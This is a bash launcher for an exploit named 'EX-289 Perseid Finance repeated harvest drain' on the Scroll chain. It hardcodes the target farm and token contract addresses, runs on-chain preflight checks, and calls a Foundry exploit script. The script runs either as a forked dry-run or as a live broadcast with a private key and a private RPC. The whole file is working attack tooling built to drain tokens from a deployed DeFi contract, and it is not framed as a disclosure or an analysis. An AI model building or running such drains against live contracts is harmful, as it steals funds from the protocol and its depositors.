#!/usr/bin/env bash
# EX-289 Perseid Finance repeated harvest drain - guarded launcher (Scroll chain id 534352).
# Default = DRY-RUN (fork simulation at pinned block; NO broadcast, NO key).
# Broadcast requires --broadcast + CONFIRM_BROADCAST=YES_BROADCAST_EX-289 + PRIVATE_KEY
# (which MUST be an existing staker key; script aborts otherwise) + PRIVATE_RPC_URL.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true
elif [[ "${1:-}" == "--dry-run" ]]; then shift || true
fi
[[ $# -eq 0 ]] || { echo "usage: $0 [--dry-run|--broadcast]" >&2; exit 2; }

RPC_URL="${RPC_URL:-https://scroll-rpc.publicnode.com}"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "534352" ]] || { echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 534352 (Scroll)" >&2; exit 2; }

FARM=0xC692CA3066C84012C616989Bc7fD9659f16DDCFd
PED=0xfeC65bFB6e5BbCC9ab8aE98f62A8AaB2EA51c495
PIN=37384070

FARM_PED="$(cast call "$PED" 'balanceOf(address)(uint256)' "$FARM" --rpc-url "$RPC_URL" | awk '{print $1}')"
TPB="$(cast call "$FARM" 'tokenPerBlock()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
[[ "$FARM_PED" != "0" ]] || { echo "ABORT: farm PED balance is already zero" >&2; exit 2; }
[[ "$TPB" == "0" ]] || { echo "ABORT: tokenPerBlock changed ($TPB); re-verify" >&2; exit 2; }
echo "Preflight OK: chain=534352 farm_PED=$FARM_PED tokenPerBlock=0"
echo "NO-GO reminder: payout is sent to the existing staker 'to' address; a fresh key gets 0 and deposit/withdraw revert."

if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX-289" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX-289" >&2; exit 2; }
  [[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: PRIVATE_KEY env var required for broadcast (never put it in a file)" >&2; exit 2; }
  [[ -n "${PRIVATE_RPC_URL:-}" ]] || { echo "ABORT: PRIVATE_RPC_URL env var required (Scroll sequencer/own RPC)" >&2; exit 2; }
  PRIV_CHAIN="$(cast chain-id --rpc-url "$PRIVATE_RPC_URL")"
  [[ "$PRIV_CHAIN" == "534352" ]] || { echo "ABORT: PRIVATE_RPC_URL chain id $PRIV_CHAIN != 534352" >&2; exit 2; }
  echo "LIVE BROADCAST MODE: NO-GO. Script aborts unless PRIVATE_KEY is an existing pool-1 staker key."
  CONFIRM_BROADCAST=true DRY_RUN=false forge script script/Exploit.s.sol:ExploitScript --rpc-url "$PRIVATE_RPC_URL" --broadcast --gas-limit 30000000 -vv
else
  echo "DRY-RUN MODE: simulating known staker via vm.prank on fork at block $PIN; no key, no broadcast."
  DRY_RUN=true forge script script/Exploit.s.sol:ExploitScript \
    --fork-url "$RPC_URL" --fork-block-number "$PIN" --gas-limit 30000000 -vv
  echo "DRY-RUN COMPLETE: no transaction signed or broadcast."
fi
